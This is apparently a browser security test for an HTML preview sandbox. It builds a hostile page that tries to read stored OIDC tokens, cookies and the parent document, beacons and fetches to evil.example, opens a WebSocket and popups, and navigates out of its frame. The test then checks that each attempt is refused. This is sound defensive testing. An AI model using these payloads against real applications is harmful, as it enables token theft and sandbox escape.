// Shows hostile HTML with the real HtmlPreview component, in a real browser, with the client
// under the Content-Security-Policy the server sends and the preview frame under its own
// (internal/webapp/webapp.go), and fails when the HTML reaches anything of the client's, any
// other host but the libraries a Claude artifact may load, or out of its frame.
// Usage: node tests/html-preview.mjs [chromium firefox webkit]
import { createServer } from 'node:http'
import { mkdtempSync, readFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { extname, join, resolve } from 'node:path'
import { build } from 'vite'
import * as pw from 'playwright'

const engines = process.argv.slice(2).length ? process.argv.slice(2) : ['chromium']
const web = resolve(import.meta.dirname, '..')
const out = mkdtempSync(join(tmpdir(), 'outpost-html-preview-'))
await build({ root: web, logLevel: 'error', build: { outDir: out, emptyOutDir: true, rollupOptions: { input: join(web, 'tests/html-preview-harness.html') } } })

const go = readFileSync(resolve(web, '../internal/webapp/webapp.go'), 'utf8')
const hash = /themeScriptHash = "([^"]+)"/.exec(readFileSync(resolve(web, '../internal/webapp/hash.go'), 'utf8'))[1]
const CSP = /h\.Set\("Content-Security-Policy", "([^"]+)"\+themeScriptHash\+"([^"]+)"\)/.exec(go).slice(1).join(hash)
// The frame's policy is a Go constant written over several lines: its quoted pieces, joined.
const FRAME_CSP = [.../"([^"]*)"/g[Symbol.matchAll](/const PreviewFramePolicy = ([\s\S]*?)\n\n/.exec(go)[1])].map((m) => m[1]).join('')
if (!FRAME_CSP.startsWith('sandbox allow-scripts;')) throw new Error('could not read PreviewFramePolicy: ' + FRAME_CSP)

const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.woff2': 'font/woff2', '.woff': 'font/woff', '.svg': 'image/svg+xml' }
let asked = []
const server = createServer((req, res) => {
  const path = new URL(req.url, 'http://x').pathname
  asked.push(path)
  if (path === '/preview-frame.html') {
    res.writeHead(200, { 'Content-Type': 'text/html', 'Content-Security-Policy': FRAME_CSP, 'X-Frame-Options': 'SAMEORIGIN' })
    return res.end(readFileSync(join(web, 'public/preview-frame.html')))
  }
  try {
    const body = readFileSync(join(out, path === '/' ? 'tests/html-preview-harness.html' : path))
    res.writeHead(200, { 'Content-Type': TYPES[extname(path)] ?? (path === '/' ? 'text/html' : 'application/octet-stream'), 'Content-Security-Policy': CSP, 'X-Frame-Options': 'DENY' })
    res.end(body)
  } catch {
    res.writeHead(404, { 'Content-Security-Policy': CSP }).end()
  }
}).listen(0, '127.0.0.1')
await new Promise((r) => server.once('listening', r))
const base = `http://127.0.0.1:${server.address().port}`

const EVIL = 'https://evil.example'
const CDN = 'https://cdnjs.cloudflare.com/ajax/libs/outpost-test/1.0.0/lib.js'
// Everything an attacker's page would try, each attempt recorded where the test can read it.
const hostile = `<!DOCTYPE html><html><head><title>Hostile</title>
<script src="${CDN}"></script>
<script src="${EVIL}/lib.js"></script>
<link rel="stylesheet" href="${EVIL}/style.css">
</head><body><h1 id="h">hostile page</h1><img src="${EVIL}/pixel.png"><iframe src="${EVIL}/inner"></iframe>
<form id="f" action="${EVIL}/form" method="post"><input name="a" value="b"></form>
<script>
const r = window.results = { ran: true, origin: window.origin, cdn: window.fromCdn === true, evilScript: window.fromEvil === true }
const attempt = (name, fn) => { try { r[name] = 'got: ' + String(fn()) } catch (e) { r[name] = 'refused' } }
attempt('ownStorage', () => localStorage.getItem('oidc.user:secret'))
attempt('ownIndexedDB', () => indexedDB.open('outpost') && 'opened')
attempt('cookie', () => document.cookie)
attempt('parentDocument', () => parent.document.body.innerHTML.length)
attempt('parentStorage', () => parent.localStorage.getItem('oidc.user:secret'))
attempt('topLocationRead', () => top.location.href)
attempt('popup', () => { const w = window.open('${EVIL}/popup'); if (!w) throw 0; return 'opened' })
navigator.sendBeacon('${EVIL}/beacon', 'x')
r.fetches = {}
const net = (name, p) => p.then(() => { r.fetches[name] = 'reached' }, () => { r.fetches[name] = 'refused' })
window.settled = Promise.all([
  net('sameOriginSecret', fetch('${'${BASE}'}/secret')),
  net('evil', fetch('${EVIL}/fetch', { mode: 'no-cors' })),
  net('socket', new Promise((ok, no) => { try { const s = new WebSocket('wss://evil.example/ws'); s.onopen = ok; s.onerror = no } catch (e) { no() } })),
])
parent.postMessage({ outpostPreview: 'ready' }, '*')
addEventListener('message', (e) => { r.secondMessage = true })
window.leave = (how) => {
  if (how === 'top') { try { top.location = '${EVIL}/top' } catch (e) { r.topNavigation = 'refused' } }
  if (how === 'form') document.getElementById('f').submit()
  if (how === 'self') location.href = '${EVIL}/self'
}
</script></body></html>`.replaceAll('${BASE}', base)

const failures = []
for (const engine of engines) {
  const browser = await pw[engine].launch()
  const context = await browser.newContext()
  let hits = []
  await context.route('**/*', (route) => {
    const url = route.request().url()
    if (url.startsWith(base) || url.startsWith('data:') || url.startsWith('blob:') || url.startsWith('about:')) return route.continue()
    hits.push(url)
    if (url === CDN) return route.fulfill({ status: 200, contentType: 'text/javascript', body: 'window.fromCdn = true' })
    if (url.endsWith('.js')) return route.fulfill({ status: 200, contentType: 'text/javascript', body: 'window.fromEvil = true' })
    return route.fulfill({ status: 200, contentType: 'text/html', body: '<!doctype html><title>elsewhere</title>' })
  })
  const check = (name, ok, detail = '') => {
    console.log(`${ok ? 'ok  ' : 'FAIL'} ${engine}: ${name}${ok ? '' : ' â€” ' + detail}`)
    if (!ok) failures.push(`${engine} ${name}: ${detail}`)
  }
  const page = await context.newPage()
  if (process.env.DEBUG_PREVIEW) page.on('console', (m) => console.log(`     ${engine} console: ${m.text().slice(0, 300)}`))
  await page.goto(base + '/')
  asked = []
  await page.evaluate((h) => window.show(h), hostile)
  // New HTML is a new frame: the one found first may be the one being replaced.
  const frameOf = async (ready = () => window.results, arg = null) => {
    for (let tries = 0; ; tries++) {
      try {
        const el = await page.waitForSelector('[data-testid="html-preview"]')
        const frame = await el.contentFrame()
        await frame.waitForFunction(ready, arg, { timeout: 20000 })
        return frame
      } catch (e) {
        if (tries >= 5 || !/detached|closed|navigat/i.test(String(e))) throw e
        await page.waitForTimeout(200)
      }
    }
  }
  let frame = await frameOf(() => window.results && window.settled)
  await frame.evaluate(() => window.settled)
  await page.waitForTimeout(400)
  const r = await frame.evaluate(() => window.results)

  check('the page is drawn and its own script runs', r.ran === true && (await frame.locator('#h').textContent()) === 'hostile page', JSON.stringify(r))
  check('it has an origin of its own', r.origin === 'null', `origin ${r.origin}`)
  for (const name of ['ownStorage', 'ownIndexedDB', 'cookie', 'parentDocument', 'parentStorage', 'topLocationRead', 'popup']) {
    check(`it is refused: ${name}`, r[name] === 'refused', String(r[name]))
  }
  for (const [name, got] of Object.entries(r.fetches)) check(`it connects nowhere: ${name}`, got === 'refused', got)
  check('the client was not asked for anything by it', !asked.includes('/secret'), asked.join(', '))
  check('a library a Claude artifact may load does load', r.cdn === true, 'the script from cdnjs did not run')
  check('a script from another host does not', r.evilScript === false, 'it ran')
  check('nothing but that library was fetched from another host', hits.every((u) => u === CDN), hits.join(', '))
  check('saying it is ready again gets it nothing', r.secondMessage !== true, 'it was sent the HTML again')
  check('the secret is still the client\'s alone', (await page.evaluate(() => localStorage.getItem('oidc.user:secret'))) === 'the-token', 'changed')

  // Getting out of the frame, each from a fresh copy of the page.
  for (const how of ['top', 'form', 'self']) {
    hits = []
    await page.evaluate(([h, how]) => window.show(h + '<script>window.results.round = "' + how + '"</' + 'script>'), [hostile, how])
    frame = await frameOf((how) => window.results && window.leave && window.results.round === how, how)
    await page.waitForTimeout(200)
    hits = []
    await frame.evaluate((h) => window.leave(h), how).catch(() => {})
    await page.waitForTimeout(700)
    check(`it cannot leave by ${how}: the client stays where it was`, page.url() === base + '/', page.url())
    check(`it cannot leave by ${how}: no other host is asked`, hits.length === 0, hits.join(', '))
  }

  // Opened on its own, outside any frame, the page is still sandboxed by its own policy.
  const alone = await context.newPage()
  await alone.goto(base + '/preview-frame.html')
  const solo = await alone.evaluate(() => { let storage; try { storage = 'got: ' + localStorage.getItem('oidc.user:secret') } catch { storage = 'refused' } return { origin: window.origin, storage } })
  check('opened directly it still has an origin of its own', solo.origin === 'null' && solo.storage === 'refused', JSON.stringify(solo))
  await browser.close()
}
server.close()
rmSync(out, { recursive: true, force: true })
if (failures.length) {
  console.error(`\n${failures.length} failed:\n` + failures.join('\n'))
  process.exit(1)
}
console.log('\nall passed')
